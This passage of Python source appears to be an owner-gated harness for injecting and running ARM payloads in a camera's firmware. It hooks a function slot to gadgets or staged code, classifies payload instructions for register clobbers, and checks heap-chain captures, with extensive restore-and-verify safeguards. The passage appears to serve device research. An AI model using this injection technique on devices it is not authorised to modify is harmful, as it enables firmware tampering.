    the m2s table island is passed in ``skip`` by the callers.
    """
    cond = (w >> 28) & 0xF
    top = (w >> 25) & 0x7
    rd = (w >> 12) & 0xF
    rn = (w >> 16) & 0xF

    def bad(*rs) -> bool:
        return any((r & 0xF) in _ABI_BAD_REGS for r in rs)

    if cond == 0xF:                                  # unconditional space
        if top == 0b101:
            return True                              # BLX(immediate): lr
        if ((w >> 24) & 0xF) in (0x4, 0x5):
            return (w & 0xF) != 0xF and bad(rn)      # NEON VLD1-4/VST1-4 writeback
        if top == 0b110:
            if (w & 0x0FF00000) == 0x0C500000:
                return bad(rd, rn)                   # MRRC2
            P, W = (w >> 24) & 1, (w >> 21) & 1
            return (P == 0 or W) and bad(rn)         # LDC2/STC2 writeback
        if top == 0b111:
            return ((w & 0x0F100010) == 0x0E100010   # MRC2 (same layout, cond=1111)
                    and bad(rd))
        return False

    if top == 0b000:
        if (w & 0x0FFFFFF0) == 0x012FFF30:
            return True                              # BLX(register): lr
        if (w & 0x0FFFFFF0) in (0x012FFF10, 0x012FFF20):
            return False                             # BX / BXJ
        if (w >> 4) & 1:                             # extra/exclusive/swap/media
            b74 = (w >> 4) & 0xF
            b2720 = (w >> 20) & 0xFF
            if b74 == 0x9:
                if b2720 in (0x10, 0x14):
                    return bad(rd)                   # SWP/SWPB
                if b2720 in (0x18, 0x19):
                    return bad(rd)                   # STREX status / LDREX
                if b2720 in (0x1B, 0x1D, 0x1F):
                    return bad(rd, rd + 1)           # LDREXB/H/D
                if b2720 in (0x1A, 0x1C, 0x1E):
                    return bad(rd)                   # STREXB/H/D
                return bad(rn, rd)                   # MUL/MLA/MLS/long multiplies
            if b74 in (0xB, 0xD, 0xF):               # extra load/store
                L, P, W = (w >> 20) & 1, (w >> 24) & 1, (w >> 21) & 1
                if (P == 0 or W) and bad(rn):
                    return True                      # base writeback
                if b74 == 0xD and not L:
                    return bad(rd, rd + 1)           # LDRD
                return bool(L) and bad(rd)           # LDRH/STRH/LDRSB/LDRSH
            return bad(rd)                           # QADD and other media
        if (w & 0x0F900000) == 0x01000000 and ((w >> 7) & 1):
            # SMLAxy/SMLAWy/SMLALxy/SMULxy (the halfword multiply family)
            return (bad(rn, rd) if ((w >> 20) & 0xFF) == 0x14 else bad(rn))
        opc = (w >> 21) & 0xF
        if (w & 0x0FFF0FF0) == 0x016F0F10:
            return bad(rd)                           # CLZ
        if (w & 0x0FBF0FFF) in (0x010F0000, 0x014F0000):
            return bad(rd)                           # MRS (CPSR/SPSR)
        if opc in (8, 9, 10, 11):
            return False                             # TST/TEQ/CMP/CMN
        return bad(rd)                               # all other DP-register ops

    if top == 0b001:                                 # DP immediate (+MOVW/MOVT/MSR imm)
        opc = (w >> 21) & 0xF
        if opc in (8, 9, 10, 11):
            return ((w >> 20) & 1) == 0 and bad(rd)  # MOVW/MOVT (MSR imm: rd=15)
        return bad(rd)

    if top in (0b010, 0b011):
        if top == 0b011 and ((w >> 4) & 1):
            return bad(rn, rd)                       # media (SEL/PKH/SSAT/BFI/...)
        L, P, W = (w >> 20) & 1, (w >> 24) & 1, (w >> 21) & 1
        if (P == 0 or W) and bad(rn):
            return True                              # base writeback
        return bool(L) and bad(rd)                   # LDR/LDRB

    if top == 0b100:                                 # LDM/STM
        L, W = (w >> 20) & 1, (w >> 21) & 1
        if W and bad(rn):
            return True                              # base writeback
        if L:
            return any(r in _ABI_BAD_REGS for r in range(16) if (w >> r) & 1)
        return False

    if top == 0b101:                                 # B / BL / BLX(imm)
        return bool((w >> 24) & 1)                   # link -> lr

    if top == 0b110:                                 # coprocessor load/store, MCRR/MRRC
        if (w & 0x0FF00000) == 0x0C500000:
            return bad(rd, rn)                       # MRRC
        coproc = (w >> 8) & 0xF
        if coproc in (10, 11) or (w & 0x0FF00000) not in (0x0C400000,):
            P, W = (w >> 24) & 1, (w >> 21) & 1
            return (P == 0 or W) and bad(rn)         # LDC/STC/VFP multiple writeback
        return False

    if top == 0b111:                                 # CDP / MCR / MRC
        return ((w & 0x0F100010) == 0x0E100010       # MRC
                and bad(rd))
    return False


def _abi_writes_bad_reg(w: int) -> bool:
    return _abi_writes_bad_reg_wide(w) if _ABI_WIDENED else _abi_writes_bad_reg_narrow(w)


def _abi_data_positions(words) -> set:
    """The data words inside an image's declared code span (T-313 C-4).

    The LDR-pc tail literal: a word loaded by ``nop; ldr pc, [pc, #0]`` is the
    branch target, not an instruction.  The image builders assert this exact
    sequence (``_check_image_memread``), so dropping that one word is a positional
    data exclusion, not a classifier guess."""
    return {i for i in range(2, len(words))
            if words[i - 2] == 0xE59FF000 and words[i - 1] == 0xE320F000}


def _abi_gate(words, pool: int, skip=()) -> list:
    code_end = len(words) - pool
    skip = set(skip) | _abi_data_positions(words)
    return [i for i in range(code_end) if i not in skip and _abi_writes_bad_reg(words[i])]


def abi_gate_current() -> list:
    """The widened gate over the currently selected memread image (the drivers'
    preflight uses it so a driver-armed image is checked by the T-313 classifier,
    not only by the standing gate copy)."""
    skip = set(range(76, 92)) if M2SREAD else set()        # the m2s's table island
    return _abi_gate(MR_IMAGE_WORDS, MR_POOL_WORDS, skip)


def preflight_images(zeropop: bool, readout: bool, memread: bool) -> bool:
    """T-307 D7: before any arm on a --run path -- the SHA-256 pins and layout
    checks (the same _check_image* the --check-image CLI runs) plus the in-process
    T-300 ABI gate (a hook payload is a callee: no write to r4-r11/sp/lr) on the
    image(s) that would be armed.  Fail-closed."""
    if zeropop:
        rc = _check_image_zeropop()
    else:
        rc = _check_image()
        if readout:
            rc |= _check_image_readout()
        if memread:
            rc |= _check_image_memread()
    bad = {}
    if zeropop or memread:
        skip = set(range(76, 92)) if M2SREAD else set()       # the m2s's table island
        v = _abi_gate(MR_IMAGE_WORDS, MR_POOL_WORDS, skip)
        if v:
            bad["memread image"] = v
    else:
        # T-313 C-4: scan the declared code spans only -- the A6 payload's 3
        # literals and the read-out image's 7 literals are data, not instructions.
        for nm, w, pool in (("A6 payload", PAYLOAD_WORDS, PAYLOAD_POOL_WORDS),
                            ("read-out image", RO_IMAGE_WORDS, RO_POOL_WORDS)):
            if nm == "read-out image" and not readout:
                continue
            v = _abi_gate(w, pool)
            if v:
                bad[nm] = v
    for nm, v in bad.items():
        print(f"FAIL ABI gate: the {nm} writes a callee-saved register at word(s) {v[:6]}")
    ok = rc == 0 and not bad
    log("PREFLIGHT " + ("PASS: the image pins/layout checks and the ABI gate" if ok else
        "FAIL: the image pins/layout checks or the ABI gate -> REFUSING (nothing armed)"))
    return ok


def restore_hook(link: "Link") -> bool:
    """Write the installed family over the +0x890 hook block and verify it.

    The verification outcome is always logged, success and failure alike: a
    silent safety-critical restore is exactly the F66 logging gap.
    """
    code, _ = link.write16(HOOK_OFF, FAMILY)
    code2, params = link.read16(HOOK_OFF)
    ok = code == 0x2001 and code2 == 0x2001 and list(params[1:5]) == FAMILY
    _safe_log("RESTORE +0x890 hook family: "
        + ("PASS - read back as the installed family" if ok else
           "FAIL - the slot did not read back as the installed family"))
    return ok


def run_round(link: "Link", confirm=None, merged: bool = False,
              readout: bool = False, memread: bool = False, mem_mode: int = 0,
              mem_arg0: int = 0, mem_arg1: int = 0, guard=None) -> int:
    """Owner-gated live round.  Every failure path restores the hook first.

    The link must already hold a session (run_live opens it).  A link that
    cannot be re-established aborts through the restore-first cleanup; a
    cleanup that cannot verify the restore says so loudly and returns non-zero.

    ``merged=True`` selects the T-241 two-pop variant (0x40002740); the default
    three-pop round (0x40002618 then 0x40002720) is byte-for-byte unchanged.
    ``readout=True`` selects the T-245 read-out round (merged pop + payload pop
    + the read-back sweep); it is a third variant, not a modifier of the other
    two, and the CLI refuses --merged together with --readout.
    """
    state: dict = {"hook_dirty": False, "guard": guard, "guard_gen": None}
    rc = 0                      # only read by _cleanup; a raised body keeps its exception
    try:
        if not _arm_guard_ok(state, link):       # T-307 D5: before ANY write
            rc = EXIT_BRN_REFUSED
        elif memread:
            rc = _round_body_memread(link, state, confirm, mem_mode, mem_arg0, mem_arg1)
        elif readout:
            rc = _round_body_readout(link, state, confirm)
        else:
            rc = (_round_body_merged if merged else _round_body)(link, state, confirm)
    except LinkLost as exc:
        log(f"ABORT: the camera link could not be re-established: {exc}")
        rc = EXIT_LINK_LOST
    finally:
        rc = _cleanup(link, state, rc)
    return rc


def _round_body(link: "Link", state: dict[str, bool], confirm=None) -> int:
    """The validated command sequence (T-236 A8); unchanged by the T-240 patch."""

    def write_hook(words: list[int]) -> bool:
        state["hook_dirty"] = True      # dirty until a read-back proves otherwise
        code, _ = link.write16(HOOK_OFF, words)
        code2, params = link.read16(HOOK_OFF)
        ok = code == 0x2001 and code2 == 0x2001 and list(params[1:5]) == list(words)
        # T-307 D1: dirty = "not verified as the installed family" (an armed slot stays
        # dirty until a restore verifies), not "the last write failed to verify"
        state["hook_dirty"] = (not ok) or list(words) != FAMILY
        return ok

    def restore() -> bool:
        ok = write_hook(FAMILY)
        _safe_log("RESTORE +0x890 hook family: "
            + ("PASS - read back as the installed family" if ok else
               "FAIL - the slot did not read back as the installed family"))
        return ok

    def install(target: int, label: str) -> bool:
        # T-307 D5: fail-closed .brn guard before EVERY arm.  T-313 C-3: if the
        # link reconnected since that guard, re-run it (and the F1 staged-image
        # re-verify) before writing; a reconnect during the write restores.
        for _attempt in range(3):
            if not _arm_guard_ok(state, link):
                log(f"{label}: NOT installed (the .brn guard refused)")
                return False
            # T-307 F1: the guard's 0x1008 sweep can run a host-path name copy over the staged
            # layout-A code (T-252/T-255); re-verify the WHOLE staged image after the guard and
            # immediately before the arm (nothing else runs in between).  Only when a guard ran.
            if state.get("guard") is not None and not payload_ok(f"{label} post-guard"):
                log(f"{label}: NOT installed (the staged image changed after the .brn guard)")
                return False
            if _guard_gen_ok(state, link):
                break
        else:
            log(f"{label}: NOT installed (the link reconnected across the .brn guard)")
            return False
        ok = write_hook(hook_block(target))
        if not _guard_gen_ok(state, link):
            log(f"{label}: the link reconnected during the arm -> restoring the slot")
            restore()
            return False
        log(f"{label}: {'installed' if ok else 'FAILED'}")
        return ok

    def read_heads():
        code, params = link.read16(0x121A)
        if code != 0x2001 or len(params) != 5:
            return None
        return params[1], params[2]

    def read_payload():
        c1, p1 = link.read16(PLACE_OFF)
        c2, p2 = link.read16(PLACE_OFF + 0x10)
        if c1 != 0x2001 or c2 != 0x2001 or len(p1) != 5 or len(p2) != 5:
            return None
        return list(p1[1:5]) + list(p2[1:5])

    def payload_ok(label: str, exempt_counter: bool = False) -> bool:
        got = read_payload()
        if not payload_image_ok(got, exempt_counter):
            log(f"ABORT: {label}: the payload bytes are not the A6 image")
            return False
        return True

    code, params = link.read16(HOOK_OFF)
    if code != 0x2001 or list(params[1:5]) != FAMILY:
        log("ABORT: the baseline hook block is not the installed family")
        return 10
    # A1 stability double-read, separated by the head read.
    first = read_payload()
    heads0 = read_heads()
    second = read_payload()
    if first is None or second is None or first != second:
        log(f"ABORT: the placement is not stable (first={first}, second={second})")
        return 11
    log(f"placement stable: {' '.join(f'{w:08X}' for w in first)}")
    # write + verify the payload
    code, _ = link.write16(PLACE_OFF, PAYLOAD_WORDS[0:4])
    code2, _ = link.write16(PLACE_OFF + 0x10, PAYLOAD_WORDS[4:8])
    if code != 0x2001 or code2 != 0x2001 or not payload_ok("write verify"):
        log("ABORT: payload write/verify failed")
        return 12
    log("payload written and verified")

    for idx, (target, label) in enumerate([(GADGET_D, "D gadget"), (GADGET_I, "I gadget")]):
        if not install(target, label):
            return 20 + idx
        _pause("OWNER: remove the card now (card-OUT); wait for the event to settle",
               link, confirm)
        log(f"{label} post heads: {read_heads()}")
        if not payload_ok(f"{label} post-pop"):
            restore()
            return 40 + idx
        if not restore():
            log("ABORT: restore after the gadget failed")
            return 30 + idx
        _pause("OWNER: reinsert the card; wait for the mount to settle", link, confirm)
        if not payload_ok(f"{label} post-mount"):
            return 41 + idx

    if not payload_ok("pre-payload"):
        return 50
    if not install(PLACE_VA, "payload"):
        return 51
    _pause("OWNER: remove the card now (the payload should run)", link, confirm)
    code, params = link.read16(PLACE_OFF + 0x1C)
    counter = params[1] if code == 0x2001 and len(params) == 5 else None
    log(f"COUNTER: {counter if counter is None else hex(counter)} (seed {COUNTER_SEED:#x})")
    log(result_line(counter))
    log(f"post-payload heads: {read_heads()}")
    if not restore():
        log("ABORT: final restore failed — do NOT reseat until the hook is verified")
        return 60
    _pause("OWNER: reinsert the card", link, confirm)
    code, params = link.read16(PLACE_OFF + 0x1C)
    final = params[1] if code == 0x2001 and len(params) == 5 else None
    log(f"final counter: {'read failed' if final is None else hex(final)}")
    log(result_line(final))
    return 0


def _round_body_merged(link: "Link", state: dict[str, bool], confirm=None) -> int:
    """T-241 two-pop round: one merged pop (0x40002740), then the payload pop.

    P0 baseline (the T-236 stability double-read), P1 shim write+verify, P2 ONE
    pop under 0x40002740 (its post-pop heads MUST differ from the pre-pop read:
    that is the live proof that the merged invocation ran and returned >= 0),
    P3 ONE pop under the host shim (the counter/heads/COLDDATA-tail reads), P4
    final reads.  The +0x890 family is restored and verified before every
    reseat cue, exactly as in the default round.

    0x40002740 is UNREFERENCED resident code (0 indexed callers, 0 raw
    B/BL/BLX(imm), no literal, no dispatcher-table entry).  This round would be
    its first-ever call; that is the variant's distinct qualitative risk and
    the reason the default plan keeps the two referenced gadgets.
    """

    def write_hook(words: list[int]) -> bool:
        state["hook_dirty"] = True      # dirty until a read-back proves otherwise
        code, _ = link.write16(HOOK_OFF, words)
        code2, params = link.read16(HOOK_OFF)
        ok = code == 0x2001 and code2 == 0x2001 and list(params[1:5]) == list(words)
        # T-307 D1: dirty = "not verified as the installed family" (an armed slot stays
        # dirty until a restore verifies), not "the last write failed to verify"
        state["hook_dirty"] = (not ok) or list(words) != FAMILY
        return ok

    def restore() -> bool:
        ok = write_hook(FAMILY)
        _safe_log("RESTORE +0x890 hook family: "
            + ("PASS - read back as the installed family" if ok else
               "FAIL - the slot did not read back as the installed family"))
        return ok

    def install(target: int, label: str) -> bool:
        # T-307 D5: fail-closed .brn guard before EVERY arm.  T-313 C-3: if the
        # link reconnected since that guard, re-run it (and the F1 staged-image
        # re-verify) before writing; a reconnect during the write restores.
        for _attempt in range(3):
            if not _arm_guard_ok(state, link):
                log(f"{label}: NOT installed (the .brn guard refused)")
                return False
            # T-307 F1: the guard's 0x1008 sweep can run a host-path name copy over the staged
            # layout-A code (T-252/T-255); re-verify the WHOLE staged image after the guard and
            # immediately before the arm (nothing else runs in between).  Only when a guard ran.
            if state.get("guard") is not None and not payload_ok(f"{label} post-guard"):
                log(f"{label}: NOT installed (the staged image changed after the .brn guard)")
                return False
            if _guard_gen_ok(state, link):
                break
        else:
            log(f"{label}: NOT installed (the link reconnected across the .brn guard)")
            return False
        ok = write_hook(hook_block(target))
        if not _guard_gen_ok(state, link):
            log(f"{label}: the link reconnected during the arm -> restoring the slot")
            restore()
            return False
        log(f"{label}: {'installed' if ok else 'FAILED'}")
        return ok

    def read_heads():
        code, params = link.read16(0x121A)
        if code != 0x2001 or len(params) != 5:
            return None
        return params[1], params[2]

    def read_payload():
        c1, p1 = link.read16(PLACE_OFF)
        c2, p2 = link.read16(PLACE_OFF + 0x10)
        if c1 != 0x2001 or c2 != 0x2001 or len(p1) != 5 or len(p2) != 5:
            return None
        return list(p1[1:5]) + list(p2[1:5])

    def payload_ok(label: str, exempt_counter: bool = False) -> bool:
        got = read_payload()
        if not payload_image_ok(got, exempt_counter):
            log(f"ABORT: {label}: the payload bytes are not the A6 image")
            return False
        return True

    def read_counter():
        code, params = link.read16(PLACE_OFF + 0x1C)
        if code != 0x2001 or len(params) != 5:
            return None
        return params[1]

    def heads_moved(pre, post) -> bool:
        return pre is not None and post is not None and pre != post

    # -- P0 baseline (unchanged T-236 structure) ------------------------------
    code, params = link.read16(HOOK_OFF)
    if code != 0x2001 or list(params[1:5]) != FAMILY:
        log("ABORT: the baseline hook block is not the installed family")
        return 10
    first = read_payload()
    heads0 = read_heads()
    second = read_payload()
    if first is None or second is None or first != second:
        log(f"ABORT: the placement is not stable (first={first}, second={second})")
        return 11
    log(f"placement stable: {' '.join(f'{w:08X}' for w in first)}")

    # -- P1 the shim (unchanged) ---------------------------------------------
    code, _ = link.write16(PLACE_OFF, PAYLOAD_WORDS[0:4])
    code2, _ = link.write16(PLACE_OFF + 0x10, PAYLOAD_WORDS[4:8])
    if code != 0x2001 or code2 != 0x2001 or not payload_ok("write verify"):
        log("ABORT: payload write/verify failed")
        return 12
    log("payload written and verified")

    # -- P2 the merged pop: ONE invocation does DCCSW + ICIALLU ---------------
    if not install(MERGED_GADGET, f"merged gadget {MERGED_GADGET:#010x}"):
        return 20
    heads_pre = read_heads()
    log(f"pre-merged-pop heads: {heads_pre}")
    _pause("OWNER: remove the card now (card-OUT); the merged pop runs DCCSW then ICIALLU",
           link, confirm)
    heads_post = read_heads()
    log(f"post-merged-pop heads: {heads_post}")
    if not heads_moved(heads_pre, heads_post):
        log(f"ABORT: the heads did not move at the merged pop (pre={heads_pre}, "
            f"post={heads_post}) - the merged invocation did not run, so no free "
            "happened; the hook was not proven")
        if not restore():
            log("ABORT: the hook restore after the no-free abort failed - do NOT reseat "
                "until the +0x890 slot is verified restored")
            return 30
        return 21
    if not payload_ok("merged post-pop"):
        if not restore():
            return 30
        return 22
    merged_counter = read_counter()
    log(f"merged post-pop counter: "
        f"{'read failed' if merged_counter is None else hex(merged_counter)} "
        f"(must stay the seed {COUNTER_SEED:#x})")
    if merged_counter is not None and merged_counter != COUNTER_SEED:
        log("ABORT: the counter moved during the merged pop - the payload must not "
            "have run (the hook never held the shim)")
        if not restore():
            return 30
        return 23
    if not restore():
        log("ABORT: restore after the merged pop failed - do NOT reseat until the "
            "+0x890 slot is verified restored")
        return 30
    _pause("OWNER: reinsert the card; wait for the mount to settle", link, confirm)
    if not payload_ok("merged post-mount"):
        return 31

    # -- P3 the payload pop under the host shim -------------------------------
    if not payload_ok("pre-payload"):
        return 40
    if not install(PLACE_VA, "payload"):
        return 41
    heads_pre = read_heads()
    log(f"pre-payload-pop heads: {heads_pre}")
    _pause("OWNER: remove the card now (the payload should run)", link, confirm)
    counter = read_counter()
    log(f"COUNTER: {counter if counter is None else hex(counter)} (seed {COUNTER_SEED:#x})")
    log(result_line(counter))
    heads_post = read_heads()
    log(f"post-payload heads: {heads_post}")
    code, tail = link.read16(0x3F0)
    log(f"post-payload COLDDATA tail: "
        f"{tail[1] if code == 0x2001 and len(tail) == 5 else 'read failed'}")
    if not heads_moved(heads_pre, heads_post):
        log(f"ABORT: the heads did not move at the payload pop (pre={heads_pre}, "
            f"post={heads_post}) - the hook did not run")
        if not restore():
            return 50
        return 42
    if not payload_ok("payload post-pop", exempt_counter=True):
        if not restore():
            return 50
        return 43
    if not restore():
        log("ABORT: final restore failed - do NOT reseat until the hook is verified")
        return 50
    _pause("OWNER: reinsert the card", link, confirm)

    # -- P4 final reads -------------------------------------------------------
    counter = read_counter()
    log(f"final counter: {'read failed' if counter is None else hex(counter)}")
    log(result_line(counter))
    code, params = link.read16(HOOK_OFF)
    log(f"final hook block: "
        f"{' '.join(f'{w:08X}' for w in params[1:5]) if code == 0x2001 else 'read failed'}")
    if not payload_ok("final", exempt_counter=True):
        return 44
    return 0


# --- T-245 read-out round: the read-back sweep and the live body -------------
def readout_result_line(sweep: dict) -> str:
    """The round's headline: the T-245 section 8 label and the marker triple."""
    label = sweep["label"]
    base = (f"counter {sweep['counter']:#010x} (n={sweep['n']}), "
            f"index {sweep['index']}/{RO_CAP}, magic {sweep['magic']:#010x}, "
            f"last {sweep['last']:#010x}")
    if label == "PASS":
        extra = ""
        if sweep["sparse"]:
            extra = (f"; SPARSE in-use chain after slot(s) {sweep['sparse']} - a "
                     "skipped node between freed ones (a PASS pattern, reported)")
        return f"ROUND RESULT: READOUT PASS - {base}{extra}"
    if label == "INCONCLUSIVE":
        return (f"ROUND RESULT: READOUT INCONCLUSIVE - {base}; the payload ran but the "
                "capture is not usable (re-plan; do not retry blindly)")
    return ("ROUND RESULT: READOUT ANOMALY - " + "; ".join(sweep["hard_failed"])
            + f" ({base}); stop, capture the numbers, do not run another pop")


def readout_sweep(state, blocks, pre_heads) -> dict:
    """Verify the read-back capture mechanically and classify it (T-245 section 8).

    ``state`` is the [COUNTER, INDEX, LAST, PAD] read at 0xD86, ``blocks`` the 26
    x 16-B output blocks, and ``pre_heads`` the (free, in-use) heads read
    immediately before the payload pop.  That last reference is the trailer's
    F0/U0: the merged pop has already pushed nodes, so it is NOT the P0 baseline
    (see the module docstring on the T-245 section 8 check-7 correction).

    A hard check failure yields ANOMALY, or INCONCLUSIVE when the capture is
    structurally empty (the payload ran, the data path did not produce a capture).
    A non-contiguous in-use chain is reported as SPARSE and does not fail: T-245
    section 8 declares a sparse run a PASS pattern.  Every check here runs against
    the captured words, so a corrupted ring, index or record fails it.
    """
    empty = {"counter": 0, "n": 0, "index": 0, "last": 0, "magic": 0, "sparse": []}
    if state is None or blocks is None or pre_heads is None:
        return dict(empty, label="INCONCLUSIVE", checks=[],
                    hard_failed=["the read-back capture is incomplete"])
    counter, index, last, pad = (int(x) & 0xFFFFFFFF for x in state)
    try:
        flat = readout_blocks_flat(blocks)
    except ValueError as exc:
        return dict(empty, label="ANOMALY", checks=[], hard_failed=[str(exc)],
                    counter=counter, index=index, last=last)

    pre = readout_prestate_words()

    def t(off: int) -> int:
        return flat[RO_TRAILER_WORD + off // 4]

    slots = [flat[RO_SLOT_WORDS * i: RO_SLOT_WORDS * (i + 1)] for i in range(RO_CAP)]
    free_heads = [s[10] for s in slots]
    magic = t(0x24)
    checks: list[dict] = []
    sparse_breaks: list[int] = []

    def add(name: str, ok: bool, detail: str = "", hard: bool = True) -> None:
        checks.append({"name": name, "ok": bool(ok), "detail": detail, "hard": hard})

    add("the 0xD86 read equals the trailer words in the 26-block sweep",
        [counter, index, last, pad] == flat[RO_COUNTER_WORD: RO_COUNTER_WORD + 4],
        f"state {counter:#x}/{index}/{last:#x}/{pad:#x}")

    n = None
    if counter >= RO_SEED and counter - RO_SEED < 0x10000:
        n = counter - RO_SEED
    add("counter = seed + n (seed 0x5A5A0000, 0 <= n < 0x10000)",
        n is not None, f"counter {counter:#010x} -> n {n}")
    if n is None:
        return {"label": "ANOMALY", "checks": checks,
                "hard_failed": [c["name"] for c in checks if c["hard"] and not c["ok"]],
                "counter": counter, "n": 0, "index": index, "last": last,
                "magic": magic, "sparse": []}

    k = min(n, RO_CAP)
    zero_slots = all(not any(s) for s in slots)
    zero_trailer = all(t(off) == 0 for off in
                       (0x00, 0x04, 0x08, 0x0C, 0x10, 0x14, 0x18, 0x1C, 0x20))
    ring_absent = all(fh == 0 for fh in free_heads)
    untouched = flat == pre

    if n == 0:
        add("n = 0: the output region is untouched except the seed", untouched)
        add("n = 0: MAGIC 0, INDEX 0, LAST 0, PAD 0",
            magic == 0 and index == 0 and last == 0 and pad == 0)
    else:
        add("MAGIC 0x52454144 (\"READ\") present", magic == RO_MAGIC,
            f"magic {magic:#010x}")
        add("INDEX = min(n, cap)", index == k, f"index {index}, min({n},{RO_CAP}) = {k}")
        add("the INDEX word in the trailer agrees", t(0x2C) == index)
        add("the COUNTER word in the trailer agrees", t(0x28) == counter)
        add("the LAST word in the trailer agrees", t(0x30) == last)
        add("the PAD words stayed zero", pad == 0 and t(0x34) == 0)
        add("every captured slot node is nonzero and word-aligned",
            all(slots[i][0] != 0 and slots[i][0] % 4 == 0 for i in range(k)))
        if n <= RO_CAP:
            add("LAST = the last captured slot's node (n <= cap)",
                last == slots[k - 1][0],
                f"last {last:#010x}, slot[{k - 1}].node {slots[k - 1][0]:#010x}")
        else:
            add("n > cap: LAST moved past slot 7 (the index stopped, the counter did not)",
                index == RO_CAP and last != slots[RO_CAP - 1][0],
                f"index {index}, last {last:#010x}, slot[7].node {slots[7][0]:#010x}")
        add("the trailer F0/U0 equal the pre-payload heads",
            (t(0x00), t(0x04)) == (int(pre_heads[0]) & 0xFFFFFFFF,
                                   int(pre_heads[1]) & 0xFFFFFFFF),
            f"trailer {t(0x00):#010x}/{t(0x04):#010x}, "
            f"heads {pre_heads[0]:#010x}/{pre_heads[1]:#010x}")
        add("every captured slot's rec equals the trailer rec",
            all(slots[i][8] == t(0x10) for i in range(k)), f"rec {t(0x10):#010x}")
        add("the free-head ring closes: slot[i].free_head = i==0 ? F0 : slot[i-1].node",
            all(free_heads[i] == (t(0x00) if i == 0 else slots[i - 1][0])
                for i in range(k)),
            "; ".join(f"slot{i} {free_heads[i]:#x}" for i in range(k)))
        sparse_breaks = [i for i in range(k - 1) if slots[i][1] != slots[i + 1][0]]
        add("the in-use next chain is contiguous (SPARSE runs are reported, not failed)",
            not sparse_breaks,
            f"breaks after slot(s) {sparse_breaks}" if sparse_breaks else "contiguous",
            hard=False)

    hard_failed = [c["name"] for c in checks if c["hard"] and not c["ok"]]
    if n == 0:
        # T-245 section 8: the event did not reach FreeResource, or the hook was
        # not reached -> INCONCLUSIVE.  A written slot with a seed counter is an
        # inconsistency, not an empty capture -> ANOMALY.
        label = "INCONCLUSIVE" if untouched else "ANOMALY"
    elif not hard_failed:
        label = "PASS"
    elif magic != RO_MAGIC and (zero_slots or zero_trailer or ring_absent):
        label = "INCONCLUSIVE"
    else:
        label = "ANOMALY"
    return {"label": label, "checks": checks, "hard_failed": hard_failed,
            "counter": counter, "n": n, "index": index, "last": last,
            "magic": magic, "sparse": sparse_breaks}


def _round_body_readout(link: "Link", state: dict[str, bool], confirm=None) -> int:
    """The T-245 read-out round: merged pop, then the payload pop + the sweep.

    P0 baseline (family, heads, placement AND output-region stability double-
    reads, COLDDATA tail) -> P1 18 code + 26 output pre-state writes, each
    verified by read-back -> P2 the merged pop (the free must happen; the
    counter, MAGIC and slots must NOT move) -> P3 the payload pop and the
    read-back sweep -> P4 final reads.  Every abort restores and logs the family
    first (T-244 discipline); the family is restored before every reseat cue.
    """

    def write_hook(words: list[int]) -> bool:
        state["hook_dirty"] = True      # dirty until a read-back proves otherwise
        code, _ = link.write16(HOOK_OFF, words)
        code2, params = link.read16(HOOK_OFF)
        ok = code == 0x2001 and code2 == 0x2001 and list(params[1:5]) == list(words)
        # T-307 D1: dirty = "not verified as the installed family" (an armed slot stays
        # dirty until a restore verifies), not "the last write failed to verify"
        state["hook_dirty"] = (not ok) or list(words) != FAMILY
        return ok

    def restore() -> bool:
        ok = write_hook(FAMILY)
        _safe_log("RESTORE +0x890 hook family: "
            + ("PASS - read back as the installed family" if ok else
               "FAIL - the slot did not read back as the installed family"))
        return ok

    def install(target: int, label: str) -> bool:
        # T-307 D5 + T-313 C-3 (no F1 post-guard re-verify here: the read-out /
        # memory-read rounds verify the whole code block with their own freshness
        # check after the install).
        for _attempt in range(3):
            if not _arm_guard_ok(state, link):
                log(f"{label}: NOT installed (the .brn guard refused)")
                return False
            if _guard_gen_ok(state, link):
                break
        else:
            log(f"{label}: NOT installed (the link reconnected across the .brn guard)")
            return False
        ok = write_hook(hook_block(target))
        if not _guard_gen_ok(state, link):
            log(f"{label}: the link reconnected during the arm -> restoring the slot")
            restore()
            return False
        log(f"{label}: {'installed' if ok else 'FAILED'}")
        return ok

    def read_block(off: int):
        code, params = link.read16(off)
        if code != 0x2001 or len(params) != 5:
            return None
        return tuple(int(w) & 0xFFFFFFFF for w in params[1:5])

    def read_blocks(off: int, count: int):
        out = []
        for i in range(count):
            b = read_block(off + 16 * i)
            if b is None:
                return None
            out.append(b)
        return out

    def read_heads():
        b = read_block(RO_HEADS_OFF)
        return None if b is None else (b[0], b[1])

    def read_state():
        b = read_block(RO_STATE_OFF)
        return None if b is None else tuple(b)

    def code_blocks_ok(label: str) -> bool:
        got = read_blocks(RO_A_OFF, RO_CODE_BLOCKS)
        want = [tuple(b) for b in readout_install_blocks()]
        ok = got is not None and got == want
        log(f"{label}: {'PASS' if ok else 'FAIL'} - the 18 code blocks "
            f"{'are' if ok else 'are NOT'} the T-245 image")
        return ok

    def freshness(label: str) -> bool:
        want = readout_install_blocks()
        b0 = read_block(RO_A_OFF)
        b1 = read_block(RO_A_OFF + 16 * (RO_CODE_BLOCKS - 1))
        ok = b0 == tuple(want[0]) and b1 == tuple(want[-1])
        log(f"{label}: code freshness {'PASS' if ok else 'FAIL'}")
        return ok

    def fail(code: int, msg: str, restore_first: bool = True) -> int:
        log(f"ABORT: {msg}")
        if not restore_first:
            return code
        hook_now = read_block(HOOK_OFF)
        if hook_now is None or hook_now != tuple(FAMILY):
            if not restore():
                log("ABORT: the restore after the abort failed - do NOT reseat until the "
                    "+0x890 slot is verified restored")
                return RC_RO_RESTORE_FAILED
            log("abort path: the hook family is restored and verified")
        return code

    pre = [tuple(b) for b in readout_prestate_blocks()]

    # -- P0 baseline ---------------------------------------------------------
    hook0 = read_block(HOOK_OFF)
    if hook0 != tuple(FAMILY):
        return fail(RC_RO_BASELINE_HOOK, "the baseline hook block is not the installed family",
                    restore_first=False)
    heads0 = read_heads()
    if heads0 is None:
        return fail(RC_RO_BASELINE_HEADS, "the baseline heads read failed",
                    restore_first=False)
    log(f"baseline heads: free {heads0[0]:#010x}, in-use {heads0[1]:#010x}")

    c1 = read_block(RO_A_OFF)
    t1 = read_block(RO_A_OFF + 16 * (RO_CODE_BLOCKS - 1))
    _ = read_block(HOOK_OFF)
    c2 = read_block(RO_A_OFF)
    t2 = read_block(RO_A_OFF + 16 * (RO_CODE_BLOCKS - 1))
    if c1 is None or t1 is None or c2 is None or t2 is None or c1 != c2 or t1 != t2:
        return fail(RC_RO_STABILITY,
                    "the placement is not stable (the first/last block changed between reads)",
                    restore_first=False)
    log("placement stable: " + " ".join(f"{w:08X}" for w in t1))

